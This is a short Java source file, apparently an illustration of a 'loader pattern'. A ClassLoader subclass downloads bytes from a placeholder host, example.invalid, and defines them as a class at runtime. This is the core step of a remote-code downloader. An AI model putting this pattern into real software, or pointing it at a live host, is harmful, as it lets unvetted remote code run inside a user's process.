package loader;
import java.io.InputStream;
import java.net.URL;
/** Loader pattern: download bytes, turn them into a class. Harmless: the host does not exist. */
public class Loader extends ClassLoader {
    public Class<?> fetch() throws Exception {
        try (InputStream in = new URL("https://example.invalid/update.bin").openStream()) {
            byte[] b = in.readAllBytes();
            return defineClass(null, b, 0, b.length);
        }
    }
}
